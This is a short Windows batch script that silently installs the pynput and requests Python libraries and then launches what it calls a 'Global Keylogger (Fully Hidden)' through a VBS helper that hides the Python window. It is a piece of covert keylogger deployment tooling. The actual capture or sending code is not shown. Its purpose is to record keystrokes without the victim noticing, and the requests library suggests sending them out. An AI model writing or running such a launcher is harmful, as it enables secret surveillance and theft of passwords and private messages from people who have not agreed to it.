@echo off
echo Installing required libraries...
pip install pynput requests > nul 2>&1
echo Installation complete!
echo Starting Global Keylogger (Fully Hidden)...

:: Run the VBS script which hides the Python window
cscript //nologo "%~dp0run_hidden.vbs"

:: Optional: Wait a moment then close the batch window
timeout /t 2 /nobreak > nul
exit